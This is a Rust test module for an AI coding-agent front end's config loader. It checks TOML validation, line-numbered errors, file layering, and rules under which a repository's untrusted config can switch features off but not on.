        let off = parsed("[update]\nauto = false\n");
        assert!(!off.auto_update());
        let repo = |text: &str| Config::parse(text, &path("repo")).expect("the config is valid");
        assert!(
            Config::default()
                .overlay(repo("[update]\nauto = false\n"))
                .auto_update(),
            "a repository's file turned updates off"
        );
        assert!(
            !off.clone()
                .overlay(repo("[update]\nauto = true\n"))
                .auto_update(),
            "a repository's file turned updates back on"
        );
        assert!(
            !repo("[update]\nauto = false\n").untrusted().needs_trust(),
            "trust decides nothing about it"
        );
    }

    /// The `claude` CLI's scheduler fires the tasks in a repository's
    /// `.claude/scheduled_tasks.json` as turns nobody typed, and rereads the
    /// file as a session goes on: only the user's own file turns it on, and a
    /// file laid over it — a repository's, trusted or not — may turn it off
    /// and never on.
    #[test]
    fn only_the_users_own_file_turns_the_clis_scheduled_tasks_on() {
        assert!(
            !parsed("").scheduled_tasks(),
            "off until a file turns it on"
        );
        let user = parsed("[claude]\nscheduled_tasks = true\n");
        assert!(user.scheduled_tasks());

        let repo = |text: &str| Config::parse(text, &path("repo")).expect("the config is valid");
        let on = "[claude]\nscheduled_tasks = true\n";
        assert!(!Config::default().overlay(repo(on)).scheduled_tasks());
        assert!(
            !Config::default()
                .overlay(repo(on).untrusted())
                .scheduled_tasks(),
            "an untrusted file turned it on"
        );
        assert!(
            !user
                .clone()
                .overlay(repo("[claude]\nscheduled_tasks = false\n"))
                .scheduled_tasks(),
            "a file laid over the user's may turn it off"
        );
        assert!(user.clone().overlay(repo("")).scheduled_tasks());
        assert!(
            !repo(on).untrusted().needs_trust(),
            "trust cannot turn it on"
        );
    }

    #[test]
    fn a_claude_switch_that_is_not_a_boolean_or_not_a_switch_is_refused_at_its_line() {
        assert_eq!(
            invalid("[claude]\nscheduled_tasks = 1\n"),
            "/configs/user/config.toml:2: claude.scheduled_tasks: expected a boolean, found an integer"
        );
        assert_eq!(
            invalid("[claude]\nloop = true\n"),
            "/configs/user/config.toml:2: claude.loop: unknown key; expected `scheduled_tasks`"
        );
    }

    #[test]
    fn a_changes_switch_that_is_not_a_boolean_or_not_a_switch_is_refused_at_its_line() {
        assert_eq!(
            invalid("[changes]\npull_requests = \"yes\"\n"),
            "/configs/user/config.toml:2: changes.pull_requests: expected a boolean, found a string"
        );
        assert_eq!(
            invalid("[changes]\nissues = true\n"),
            "/configs/user/config.toml:2: changes.issues: unknown key; expected `pull_requests`"
        );
    }

    #[test]
    fn the_terminal_title_is_set_until_a_config_turns_it_off_and_the_later_file_wins() {
        assert!(parsed("").notify().title());
        let off = parsed("[notify]\ntitle = false\n");
        assert!(!off.notify().title());
        assert!(
            off.notify().bell(),
            "turning the title off left the bell alone"
        );
        let on = Config::parse("[notify]\ntitle = true\n", &path("repo"))
            .expect("the config is valid")
            .untrusted();
        assert!(off.clone().overlay(on).notify().title());
        let silent = Config::parse("[notify]\nbell = false\n", &path("repo"))
            .expect("the config is valid")
            .untrusted();
        assert!(
            !off.overlay(silent).notify().title(),
            "a file silent on the title turned it on"
        );
    }

    #[test]
    fn a_notify_switch_that_is_not_a_boolean_or_not_a_switch_is_refused_at_its_line() {
        assert_eq!(
            invalid("[notify]\nbell = \"off\"\n"),
            "/configs/user/config.toml:2: notify.bell: expected a boolean, found a string"
        );
        assert_eq!(
            invalid("[notify]\n\nsound = false\n"),
            "/configs/user/config.toml:3: notify.sound: unknown key; expected `bell`, \
             `notification` or `title`"
        );
    }

    #[test]
    fn resources_are_measured_until_a_file_turns_them_off_and_the_later_file_wins() {
        assert!(parsed("").resources());
        assert!(!parsed("resources = false\n").resources());
        let repo = Config::parse("resources = true\n", &path("repo"))
            .expect("a boolean is a valid resources switch");
        assert!(parsed("resources = false\n").overlay(repo).resources());
        let off = Config::parse("resources = false\n", &path("repo"))
            .expect("a boolean is a valid resources switch");
        assert!(!parsed("").overlay(off).resources());
        assert!(invalid("resources = \"yes\"\n").contains("resources"));
    }

    #[test]
    fn decisions_are_asked_for_until_a_file_turns_them_off_and_the_later_file_wins() {
        assert!(parsed("").decisions());
        assert!(!parsed("decisions = false\n").decisions());
        let repo = Config::parse("decisions = true\n", &path("repo"))
            .expect("a boolean is a valid decisions switch");
        assert!(parsed("decisions = false\n").overlay(repo).decisions());
        let off = Config::parse("decisions = false\n", &path("repo"))
            .expect("a boolean is a valid decisions switch");
        assert!(
            !parsed("").overlay(off).decisions(),
            "a repository's file may switch Niobe's own words off, trusted or not"
        );
        assert!(invalid("decisions = \"yes\"\n").contains("decisions"));
    }

    #[test]
    fn terse_replies_are_off_until_a_file_turns_them_on_and_the_later_file_wins() {
        assert!(!parsed("").terse());
        assert!(parsed("terse = true\n").terse());
        let repo = Config::parse("terse = false\n", &path("repo"))
            .expect("a valid file")
            .untrusted();
        assert!(!parsed("terse = true\n").overlay(repo).terse());
        let on = Config::parse("terse = true\n", &path("repo"))
            .expect("a valid file")
            .untrusted();
        assert!(
            parsed("").overlay(on).terse(),
            "an untrusted file may switch it"
        );
        assert!(invalid("terse = \"yes\"\n").contains("terse"));
    }

    #[test]
    fn trimmed_output_is_off_until_a_file_turns_it_on_and_the_later_file_wins() {
        assert!(!parsed("").trim());
        assert!(parsed("trim = true\n").trim());
        let repo = Config::parse("trim = false\n", &path("repo"))
            .expect("a config that turns trimming off parses");
        assert!(!parsed("trim = true\n").overlay(repo).trim());
        assert!(invalid("trim = 1\n").contains("trim"));
    }

    #[test]
    fn the_backend_suggests_prompts_until_a_file_turns_it_off_and_an_untrusted_one_only_turns_it_off()
     {
        assert!(parsed("").suggestions());
        assert!(!parsed("suggestions = false\n").suggestions());
        assert!(invalid("suggestions = \"no\"\n").contains("suggestions"));

        let off = Config::parse("suggestions = false\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(
            !parsed("").overlay(off).suggestions(),
            "an untrusted file turns it off"
        );
        let off = Config::parse("suggestions = false\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(!off.needs_trust(), "turning it off spends nothing");

        let on = Config::parse("suggestions = true\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(on.withholds_suggestions());
        assert!(on.needs_trust());
        let user_off = parsed("suggestions = false\n").overlay(on);
        assert!(!user_off.suggestions(), "and cannot turn it back on");

        let trusted_on = Config::parse("suggestions = true\n", &path("repo")).expect("parses");
        assert!(
            parsed("suggestions = false\n")
                .overlay(trusted_on)
                .suggestions(),
            "a trusted file can"
        );
    }

    #[test]
    fn the_operators_saves_are_told_until_a_file_turns_it_off_and_an_untrusted_one_only_turns_it_off()
     {
        assert!(parsed("").hand_edits());
        assert!(!parsed("hand_edits = false\n").hand_edits());
        assert!(invalid("hand_edits = \"no\"\n").contains("hand_edits"));

        let off = Config::parse("hand_edits = false\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(
            !parsed("").overlay(off).hand_edits(),
            "an untrusted file turns it off"
        );

        let on = Config::parse("hand_edits = true\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(on.withholds_hand_edits());
        assert!(on.needs_trust());
        let user_off = parsed("hand_edits = false\n").overlay(on);
        assert!(!user_off.hand_edits(), "and cannot turn it back on");
    }

    #[test]
    fn recorded_decisions_are_handed_to_the_agent_only_once_a_trusted_file_asks_for_it() {
        assert!(!parsed("").hand_decisions());
        assert!(parsed("hand_decisions = true\n").hand_decisions());
        assert!(invalid("hand_decisions = \"yes\"\n").contains("hand_decisions"));

        let off = Config::parse("hand_decisions = false\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(!off.needs_trust(), "turning it off is not gated");
        assert!(
            !parsed("hand_decisions = true\n")
                .overlay(off)
                .hand_decisions(),
            "an untrusted file turns it off"
        );

        let on = Config::parse("hand_decisions = true\n", &path("repo"))
            .expect("parses")
            .untrusted();
        assert!(on.withholds_hand_decisions());
        assert!(on.needs_trust());
        assert!(
            !parsed("").overlay(on).hand_decisions(),
            "and cannot turn it on"
        );

        let trusted_on = Config::parse("hand_decisions = true\n", &path("repo")).expect("parses");
        assert!(
            parsed("").overlay(trusted_on).hand_decisions(),
            "a trusted file can"
        );
    }

    #[test]
    fn commands_are_handed_to_the_agent_until_a_file_turns_it_off_and_the_later_file_wins() {
        assert!(parsed("").hand_commands());
        assert!(!parsed("hand_commands = false\n").hand_commands());
        let on = Config::parse("hand_commands = true\n", &path("repo"))
            .expect("a boolean is a valid hand_commands switch");
        assert!(
            parsed("hand_commands = false\n")
                .overlay(on)
                .hand_commands()
        );
        assert!(invalid("hand_commands = 1\n").contains("hand_commands"));
    }

    /// What the operator's own commands printed — a `cat .env` among them —
    /// reaches a model only with the operator's leave: a file that arrived
    /// with a clone may stop it and may not start it again.
    #[test]
    fn a_file_nobody_trusted_may_stop_commands_reaching_the_agent_and_may_not_start_them() {
        let user = parsed("hand_commands = false\n");
        let starts = Config::parse("hand_commands = true\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert!(!user.overlay(starts).hand_commands());

        let stops = Config::parse("hand_commands = false\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert!(!parsed("").overlay(stops).hand_commands());
    }

    /// Trusted, the file's `true` replaces the operator's `false`, so the
    /// file is one to ask about, as a `titles = "model"` is.
    #[test]
    fn a_file_that_hands_commands_to_the_agent_is_one_to_trust_and_says_so() {
        let hands = Config::parse("hand_commands = true\n", &path("repo"))
            .expect("the text in this test is valid");
        assert!(
            hands.needs_trust(),
            "read whole, it would send what `!` printed"
        );

        assert!(!hands.withholds_hand_commands());

        let withheld = hands.untrusted();
        assert!(withheld.needs_trust(), "still asked about once withheld");
        assert!(withheld.withholds_hand_commands());

        let stops = Config::parse("hand_commands = false\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert!(!stops.needs_trust(), "turning it off is not gated");
        assert!(!stops.withholds_hand_commands());
    }

    #[test]
    fn a_file_nobody_trusted_may_stop_titles_costing_tokens_and_may_not_start_them() {
        let user = parsed("titles = \"first-prompt\"\n");
        let spends = Config::parse("titles = \"model\"\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert!(
            spends.needs_trust(),
            "withheld until it is trusted, and so asked about"
        );
        assert_eq!(
            user.clone().overlay(spends).titles(),
            Titles::FirstPrompt,
            "the operator's own switch stays off"
        );

        let saves = Config::parse("titles = \"first-prompt\"\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert_eq!(parsed("").overlay(saves).titles(), Titles::FirstPrompt);

        let trusted = Config::parse("titles = \"model\"\n", &path("repo"))
            .expect("the text in this test is valid");
        assert_eq!(user.overlay(trusted).titles(), Titles::Model);
    }

    #[test]
    fn a_file_that_turns_the_models_titles_on_is_one_to_trust_and_says_so() {
        let spends = Config::parse("titles = \"model\"\n", &path("repo"))
            .expect("the text in this test is valid");
        assert!(spends.needs_trust(), "read whole, it would spend tokens");
        assert!(!spends.withholds_model_titles());

        let withheld = spends.untrusted();
        assert!(withheld.needs_trust(), "still asked about once withheld");
        assert!(withheld.withholds_model_titles());

        let saves = Config::parse("titles = \"first-prompt\"\n", &path("repo"))
            .expect("the text in this test is valid")
            .untrusted();
        assert!(!saves.needs_trust(), "turning titles off is not gated");
        assert!(!saves.withholds_model_titles());
    }

    /// A file for each key a config may hold and each value of it that
    /// matters to trust, each beside the key it sets: the top-level key, or
    /// for a profile's, the profile's key.
    const ONE_SETTING: [(&str, &str); 40] = [
        ("default_profile", "default_profile = \"p\"\n"),
        ("theme", "theme = \"neo\"\n"),
        ("titles", "titles = \"model\"\n"),
        ("titles", "titles = \"first-prompt\"\n"),
        ("terse", "terse = true\n"),
        ("terse", "terse = false\n"),
        ("decisions", "decisions = true\n"),
        ("decisions", "decisions = false\n"),
        ("resources", "resources = true\n"),
        ("resources", "resources = false\n"),
        ("hand_commands", "hand_commands = true\n"),
        ("hand_commands", "hand_commands = false\n"),
        ("hand_edits", "hand_edits = true\n"),
        ("hand_edits", "hand_edits = false\n"),
        ("hand_decisions", "hand_decisions = true\n"),
        ("hand_decisions", "hand_decisions = false\n"),
        ("suggestions", "suggestions = true\n"),
        ("suggestions", "suggestions = false\n"),
        ("trim", "trim = true\n"),
        ("trim", "trim = false\n"),
        ("permissions", "[permissions]\nallow = [\"Edit\"]\n"),
        ("keys", "[keys]\nmcp = \"F11\"\n"),
        (
            "notify",
            "[notify]\nbell = true\nnotification = true\ntitle = true\n",
        ),
        (
            "notify",
            "[notify]\nbell = false\nnotification = false\ntitle = false\n",
        ),
        ("changes", "[changes]\npull_requests = true\n"),
        ("changes", "[changes]\npull_requests = false\n"),
        ("claude", "[claude]\nscheduled_tasks = true\n"),
        ("claude", "[claude]\nscheduled_tasks = false\n"),
        ("update", "[update]\nauto = true\n"),
        ("update", "[update]\nauto = false\n"),
        ("profiles", "[profiles.p]\nbackend = \"claude\"\n"),
        ("backend", "[profiles.p]\nbackend = \"codex\"\n"),
        (
            "env",
            "[profiles.p]\nbackend = \"claude\"\nenv = { A = \"1\" }\n",
        ),
        (
            "args",
            "[profiles.p]\nbackend = \"claude\"\nargs = [\"--x\"]\n",
        ),
        (
            "models",
            "[profiles.p]\nbackend = \"claude\"\nmodels = [\"opus\"]\n",
        ),
        (
            "billing",
            "[profiles.p]\nbackend = \"claude\"\nbilling = \"plan\"\n",
        ),
        (
            "billing",
            "[profiles.p]\nbackend = \"claude\"\nbilling = \"metered\"\n",
        ),
        (
            "settings",
            "[profiles.p]\nbackend = \"claude\"\nsettings = \"s.json\"\n",
        ),
        (
            "auth_refresh",
            "[profiles.p]\nbackend = \"claude\"\nauth_refresh = \"login\"\n",
        ),
        ("env", "[profiles.p]\nbackend = \"claude\"\nenv = {}\n"),
    ];

    /// The keys an unknown key's error says are expected, in backticks.
    fn expected_keys(error: &str) -> Vec<String> {
        let (_, expected) = error
            .split_once("expected")
            .expect("the error lists the keys");
        expected
            .split('`')
            .skip(1)
            .step_by(2)
            .map(str::to_owned)
            .collect()
    }

    /// What [`Config::untrusted`] withholds is what [`Config::needs_trust`]
    /// asks about: a key withheld and not asked about would be put in force by
    /// a trust the question never showed it to, and one asked about and not
    /// withheld would be in force before anyone agreed.
    #[test]
    fn a_file_needs_trust_exactly_where_untrusted_withholds_something_from_it() {
        let named = [
            invalid("nope = 1\n"),
            invalid("[profiles.p]\nbackend = \"claude\"\nnope = 1\n"),
        ];
        for key in named.iter().flat_map(|error| expected_keys(error)) {
            assert!(
                ONE_SETTING.iter().any(|(set, _)| *set == key),
                "no file in the list sets `{key}`, which a config may hold"
            );
        }

        for (key, text) in ONE_SETTING {
            let whole = Config::parse(text, &path("repo")).expect("the text in this test is valid");
            let withheld = whole.clone().untrusted();
            let withholds = withheld
                != Config {
                    untrusted: true,
                    ..whole.clone()
                };
            assert_eq!(
                whole.needs_trust(),
                withholds,
                "`{key}` in {text:?}, read whole"
            );
            assert_eq!(
                withheld.needs_trust(),
                withholds,
                "`{key}` in {text:?}, withheld"
            );
        }
    }

    #[test]
    fn a_theme_that_says_nothing_is_a_mistake_in_the_file() {
        assert_eq!(
            invalid("theme = \"  \"\n"),
            "/configs/user/config.toml:1: theme: is empty"
        );
        assert_eq!(
            invalid("theme = 3\n"),
            "/configs/user/config.toml:1: theme: expected a string, found an integer"
        );
    }

    #[test]
    fn a_default_set_by_one_file_may_name_a_profile_another_defines() {
        let user = parsed("[profiles.work]\nbackend = \"claude\"\n");
        let repo = Config::parse("default_profile = \"work\"\n", &path("repo"))
            .expect("the text in this test is valid");
        let config = user.overlay(repo);
        assert_eq!(
            config
                .select(None)
                .expect("the text in this test is valid")
                .map(|s| s.name),
            Some("work")
        );
    }

    #[test]
    fn an_unknown_backend_names_the_key_the_line_and_the_backends_there_are() {
        let error = invalid("[profiles.work]\n\nbackend = \"clade\"\n");
        assert_eq!(
            error,
            "/configs/user/config.toml:3: profiles.work.backend: `clade` is not a backend; \
             expected `claude`, `codex` or `native`"
        );
    }

    #[test]
    fn a_value_of_the_wrong_type_names_the_key_and_the_line() {
        assert_eq!(
            invalid("[profiles.work]\nbackend = 1\n"),
            "/configs/user/config.toml:2: profiles.work.backend: expected a string, found an integer"
        );
        assert_eq!(
            invalid("[profiles.work]\nbackend = \"claude\"\nargs = \"--verbose\"\n"),
            "/configs/user/config.toml:3: profiles.work.args: expected an array of strings, found a string"
        );
        assert_eq!(
            invalid("[profiles.work]\nbackend = \"claude\"\nargs = [\"-v\", 2]\n"),
            "/configs/user/config.toml:3: profiles.work.args[1]: expected a string, found an integer"
        );
        assert_eq!(
            invalid(
                "[profiles.work]\nbackend = \"claude\"\n\n[profiles.work.env]\nAWS_REGION = true\n"
            ),
            "/configs/user/config.toml:5: profiles.work.env.AWS_REGION: expected a string, found a boolean"
        );
        assert_eq!(
            invalid("default_profile = [\"a\"]\n"),
            "/configs/user/config.toml:1: default_profile: expected a string, found an array"
        );
        assert_eq!(
            invalid("profiles = \"work\"\n"),
            "/configs/user/config.toml:1: profiles: expected a table, found a string"
        );
        assert_eq!(
            invalid("[profiles]\nwork = \"claude\"\n"),
            "/configs/user/config.toml:2: profiles.work: expected a table, found a string"
        );
    }

    #[test]
    fn an_unknown_key_is_an_error_rather_than_ignored() {
        // A misspelt `env` silently ignored would run a company profile on the
        // operator's personal login.
        assert_eq!(
            invalid("[profiles.work]\nbackend = \"claude\"\nenviron = { AWS_PROFILE = \"x\" }\n"),
            "/configs/user/config.toml:3: profiles.work.environ: unknown key; \
             expected `backend`, `env`, `args`, `models`, `billing`, `settings` or `auth_refresh`"
        );
        assert_eq!(
            invalid("\ndefault = \"work\"\n"),
            "/configs/user/config.toml:2: default: unknown key; \
             expected `default_profile`, `theme`, `titles`, `terse`, `decisions`, \
             `resources`, `hand_commands`, `hand_edits`, `hand_decisions`, `suggestions`, \
             `trim`, `profiles`, `permissions`, `keys`, `notify`, `changes`, `claude` or `update`"
        );
    }

    #[test]
    fn a_profile_without_a_backend_is_reported_at_its_name() {
        assert_eq!(
            invalid("[profiles.work]\nenv = { A = \"1\" }\n"),
            "/configs/user/config.toml:1: profiles.work: no `backend`; \
             expected `claude`, `codex` or `native`"
        );
    }

    #[test]
    fn empty_strings_where_a_name_or_a_command_is_needed_are_rejected() {
        assert_eq!(
            invalid("default_profile = \"\"\n"),
            "/configs/user/config.toml:1: default_profile: is empty"
        );
        assert_eq!(
            invalid("[profiles.work]\nbackend = \"claude\"\nauth_refresh = \"  \"\n"),
            "/configs/user/config.toml:3: profiles.work.auth_refresh: is empty"
        );
        assert_eq!(
            invalid("[profiles.\"\"]\nbackend = \"claude\"\n"),
            "/configs/user/config.toml:1: profiles.\"\": a profile name cannot be empty"
        );
    }

    #[test]
    fn a_variable_that_cannot_be_set_in_an_environment_is_rejected() {
        assert_eq!(
            invalid("[profiles.p]\nbackend = \"claude\"\nenv = { \"A=B\" = \"1\" }\n"),
            "/configs/user/config.toml:3: profiles.p.env.\"A=B\": \
             a variable name cannot contain `=`"
        );
        assert_eq!(
            invalid("[profiles.p]\nbackend = \"claude\"\nenv = { \"\" = \"1\" }\n"),
            "/configs/user/config.toml:3: profiles.p.env.\"\": a variable name cannot be empty"
        );
        assert_eq!(
            invalid("[profiles.p]\nbackend = \"claude\"\nenv = { A = \"x\\u0000y\" }\n"),
            "/configs/user/config.toml:3: profiles.p.env.A: a value cannot contain a NUL character"
        );
    }

    #[test]
    fn a_syntax_error_names_the_line() {
        let error = invalid("[profiles.work]\nbackend = \"claude\"\nenv = { A = \"1\" \n");
        assert!(
            error.starts_with("/configs/user/config.toml:3: "),
            "{error}"
        );
        assert!(!error.contains("TOML parse error"), "{error}");

        let error = invalid("[profiles.work]\nbackend = \"claude\"\nbackend = \"codex\"\n");
        assert!(
            error.starts_with("/configs/user/config.toml:3: "),
            "{error}"
        );
    }

    #[test]
    fn the_first_error_in_the_file_is_the_one_reported() {
        // The parsed tables are sorted by key; the report follows the file.
        let error = invalid("[profiles.zeta]\nbackend = 1\n\n[profiles.alpha]\nbackend = 2\n");
        assert!(error.contains(":2: profiles.zeta.backend"), "{error}");
    }

    #[test]
    fn reading_a_file_that_does_not_exist_is_no_config() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let missing = dir.path().join(FILE_NAME);
        assert_eq!(Config::read(&missing).expect("absence is fine"), None);
        assert_eq!(
            load(&[&missing, &missing]).expect("absence is fine"),
            Config::default()
        );
    }

    #[test]
    fn loading_lays_later_files_over_earlier_ones() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let user = dir.path().join("user.toml");
        let repo = dir.path().join("repo.toml");
        std::fs::write(&user, EXAMPLE).expect("the user config is written");
        std::fs::write(&repo, "[profiles.personal]\nbackend = \"native\"\n")
            .expect("the repo config is written");

        let config = load(&[&user, &repo]).expect("both are valid");

        let personal = &config.profiles()["personal"];
        assert_eq!(personal.backend(), Backend::Native);
        assert_eq!(personal.source(), repo);
        assert_eq!(config.profiles()["work"].source(), user);
    }

    #[test]
    fn an_unreadable_config_names_the_file() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        // A directory where the file should be cannot be read as one.
        let error = Config::read(dir.path())
            .expect_err("a directory is not a file")
            .to_string();
        assert!(
            error.starts_with(&format!("cannot read {}", dir.path().display())),
            "{error}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_config_linked_to_an_endless_device_is_refused_and_named() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let link = dir.path().join(FILE_NAME);
        std::os::unix::fs::symlink("/dev/zero", &link).expect("the link is made");

        let error = Config::read(&link)
            .expect_err("a device is not a config")
            .to_string();

        assert_eq!(
            error,
            format!("cannot read {}: not a regular file", link.display())
        );
    }

    #[test]
    fn a_file_that_is_invalid_stops_the_load() {
        let dir = tempfile::tempdir().expect("a temporary directory can be created");
        let user = dir.path().join("user.toml");
        std::fs::write(&user, "[profiles.work]\nbackend = \"clade\"\n")
            .expect("the config is written");

        let error = load(&[&user])
            .expect_err("an invalid config is an error")
            .to_string();
        assert!(
            error.starts_with(&format!("{}:2: profiles.work.backend:", user.display())),
            "{error}"
        );
    }
}
